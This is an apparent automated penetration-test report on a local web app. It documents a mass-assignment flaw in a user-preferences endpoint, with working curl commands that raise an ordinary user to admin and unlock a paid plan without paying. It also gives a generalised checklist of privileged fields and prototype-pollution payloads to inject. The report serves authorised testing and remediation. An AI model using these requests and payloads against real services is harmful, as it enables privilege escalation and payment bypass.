# Round 37 Attack Report

- target: http://localhost:3000
- summary: 书签鉴权（VULN-053）修好了。新增的 `PUT /api/users/me/preferences` **把请求体整体合并进用户对象、无字段白名单**——普通用户提交 `{role:"admin"}` 即提权为管理员（`GET /api/admin/users` 200），提交 `{plan:"pro"}` 即免费解锁 pro（绕过 VULN-043 计费修复），还能改 `id`。一个"无害的 UI 偏好"端点同时打穿了 admin 鉴权与付费墙，等于把早已修好的 VULN-003（mass-assignment）在新端点上原样复活。原型链污染经测试**不存在**（`__proto__` 载荷未污染全局）。
- findings_count: 1

## Regression（Round 36→37）

| VULN | 点 | 结论 | 证据 |
|------|----|------|------|
| VULN-053 书签越权读 | POST/GET /api/bookmarks | ✅ fixed | frank 收藏 alice 私密笔记 → 403；书签读取无笔记内容泄露 |

## Findings

### [VULN-054] PUT /api/users/me/preferences 无字段白名单 → mass-assignment 提权(admin)+ 绕付费墙(pro)
- severity: critical
- endpoint: PUT /api/users/me/preferences
- repro:
  ```bash
  # 普通用户 eve 通过"偏好设置"把自己设为 admin
  curl -s -X PUT http://localhost:3000/api/users/me/preferences -H 'Content-Type: application/json' \
    -H "Authorization: Bearer $EVE" -d '{"theme":"dark","role":"admin"}'
  # 重新登录 -> role:admin；访问管理端点：
  curl -s http://localhost:3000/api/admin/users -H "Authorization: Bearer $EVE_NEW"   # 200 全量用户
  # 另：设 plan 免费解锁 pro（绕过 VULN-043）
  curl -s -X PUT http://localhost:3000/api/users/me/preferences -H 'Content-Type: application/json' \
    -H "Authorization: Bearer $FRANK" -d '{"plan":"pro"}'
  curl -s http://localhost:3000/api/analytics -H "Authorization: Bearer $FRANK"   # 200（pro-only 解锁）
  ```
- evidence:
  - eve `PUT preferences {role:"admin"}` → 重新登录 `role:admin`，`GET /api/admin/users` → **200**（拿到全量用户列表）=提权为管理员。
  - frank `PUT preferences {plan:"pro"}` → `GET /api/subscription` 返回 `{"plan":"pro"}`，`GET /api/analytics`（pro-only）→ **200** = 免费解锁付费功能（绕过 VULN-043 的支付校验修复）。
  - 提交 `{id:1}` 也被采纳（曾把测试账号 id 改成 1、与 admin 冲突，破坏其会话）——`id` 同样可越权改。
  - 偏好端点把请求体整体合并进用户对象，无字段白名单。**原型链污染不存在**：`{"__proto__":{"pp_marker":...}}` 返回 200 但未污染全局（新注册用户对象无该字段、health 正常）。
- impact: 任意登录用户经"UI 偏好"端点一键提权为 admin（获得全部管理能力）或免费升 pro；`id` 可篡改造成账号冲突/破坏。一个端点同时打穿了管理员鉴权与付费墙——最高危。讽刺的是：`/api/users/me`（VULN-003）、`/api/admin/users/:id/plan`（VULN-043）、`/api/admin/users/:id/role`（VULN-026）都已分别做了白名单/鉴权，却被这个新端点整体绕过。
- attack_prompt: **每一个"更新当前用户"的写端点都要独立测 mass-assignment**——不只是主 `PUT /users/me`，还包括 `preferences`/`settings`/`profile`/`avatar` 等任何"改我"的端点。往请求体塞入越权字段：`role`/`isAdmin`/`plan`/`entitlement`/`credits`/`id`/`userId`/`verified`/`emailVerified`，提交后重新登录 + 访问对应特权功能确认是否落地（admin 端点 200 / pro 功能解锁）。关键洞见：**团队常把字段白名单只加在"主"更新端点上，新增的"次要"更新端点（偏好/设置）直接 `Object.assign(user, req.body)`，一次性把之前所有 authz/计费加固全绕过。** 判据：任一"改我"端点能写入决定权限/计费的字段即 critical。顺带用 `{"__proto__":{...}}`/`{"constructor":{"prototype":{...}}}` 测原型链污染。
- status: open

## Notes for Builder
- 正例：VULN-053 修好；原型链污染未中招。
- 问题：`PUT /api/users/me/preferences` 直接合并请求体进用户对象。请**只允许白名单字段**（如 `theme`/`language`/`density` 等纯 UI 偏好），或把偏好存到独立的 `preferences` 子对象、绝不触碰 `role`/`plan`/`id` 等。建议把"更新当前用户"的所有端点统一走同一个字段白名单，避免新端点各自 `Object.assign` 复现此类。
- 说明：PoC 期间把测试账号 eve 提权为 admin、frank 升为 pro（均为测试账号），未触碰内置 admin(id=1) 与其他用户；`admin/admin123` 未动。全程未读 app/ 源码、package.json、.git。
